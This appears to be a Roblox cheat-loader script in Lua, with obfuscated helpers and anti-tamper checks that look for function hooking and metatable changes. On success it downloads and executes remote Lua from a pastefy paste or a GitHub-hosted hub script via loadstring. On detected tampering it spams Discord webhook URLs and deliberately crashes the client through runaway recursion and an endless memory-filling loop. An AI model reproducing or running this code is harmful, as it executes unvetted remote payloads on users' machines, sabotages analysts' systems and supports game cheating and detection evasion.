
local u1 = getmetatable(game)
local ___namecall = u1.__namecall
local ___index = u1.__index
local u4 = 50

local function u10()
    local v5, v6 = pcall(function()
        return debug.getinfo(2)
    end)

    if not v5 then
        return true
    end

    local v7 = 0

    while v6 and v7 < u4 do
        local u8 = v7 + 1
        local v9

        v9, v6 = pcall(function()
            return debug.getinfo(u8 + 2)
        end)

        if not v9 then
            v7 = u8

            break
        end

        v7 = u8
    end

    return v7 < u4
end
local function u11()
    task.wait(math.random(1, 15) / 1000)
end
local function u15()
    local function u12() end

    local v13 = u12

    pcall(function()
        if hookfunction then
            hookfunction(u12, function() end)
        end
    end)

    if u12 ~= v13 then
        return true
    end

    local u14 = {}

    setmetatable(u14, {
        __index = function() end,
    })

    return not pcall(function()
        function u14.__index() end
    end)
end

local _, _ = (function()
    return function(p16)
        local v17 = tick() % 255
        local v18 = {}

        for v19 = 1, #p16 do
            v18[v19] = string.char(bit32.bxor(string.byte(p16, v19), math.floor(v17)))
        end

        return table.concat(v18)
    end, function(p20, p21)
        local v22 = {}

        for v23 = 1, #p20 do
            v22[v23] = string.char(bit32.bxor(string.byte(p20, v23), math.floor(p21)))
        end

        return table.concat(v22)
    end
end)()

local function u24()
    u11()

    if u10() then
        if u15() then
            return false
        elseif u1 == getmetatable(game) then
            return ___namecall == u1.__namecall and ___index == u1.__index
        else
            return false
        end
    else
        return false
    end
end
local function u30(p25)
    local v26 = 'abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789-_'
    local v27 = {}

    for v28 = 1, p25 do
        local v29 = math.random(1, #v26)

        v27[v28] = v26:sub(v29, v29)
    end

    return table.concat(v27)
end
local function v36()
    for _ = 1, 500 do
        local v31 = 'https://discord.com/api/webhooks/' .. math.random(1e17, 9e17) .. '/' .. u30(68)
        local v32 = 'https://discord.com/api/webhooks/' .. math.random(1e17, 9e17) .. '/' .. u30(68)
        local v33 = 'https://ptb.discord.com/api/webhooks/' .. math.random(1e17, 9e17) .. '/' .. u30(68)
        local v34 = 'https://canary.discord.com/api/webhooks/' .. math.random(1e17, 9e17) .. '/' .. u30(68)
        local v35 = 'https://discord.com/api/webhooks/' .. math.random(1e17, 9e17) .. '/' .. u30(68)

        game:HttpGet(v31)
        game:HttpGet(v32)
        game:HttpGet(v33)
        game:HttpGet(v34)
        game:HttpGet(v35)
    end
end
local function u39(p37)
    local u38 = p37 or 0

    if u38 <= 10000 then
        (function()
            return u39(u38 + 1)
        end)()
    end
end
local function u42()
    local function u41(p40)
        if p40 > 0 then
            return u41(p40 - 1) + u41(p40 - 1)
        end
    end

    u41(999999)
end

if u24() then
    task.spawn(function()
        while task.wait(5) do
            if not u24() then
                pcall(u39)
                pcall(u42)
                task.wait(0.1)

                while true do
                    task.wait()
                end
            end
        end
    end)
    u11()

    if game.PlaceId ~= 109983668079237 then
        loadstring(game:HttpGet('https://pastefy.app/OqMCs93p/raw'))()
    else
        loadstring(game:HttpGet('https://raw.githubusercontent.com/MoziIOnTop/MoziIHub/refs/heads/main/AdminAdminSahur'))()
    end

    return
else
    pcall(v36)
    pcall(u39)
    pcall(u42)

    while true do
        local v43 = {}

        for v44 = 1, 100000 do
            v43[v44] = string.rep('a', 1000)
        end
    end
end
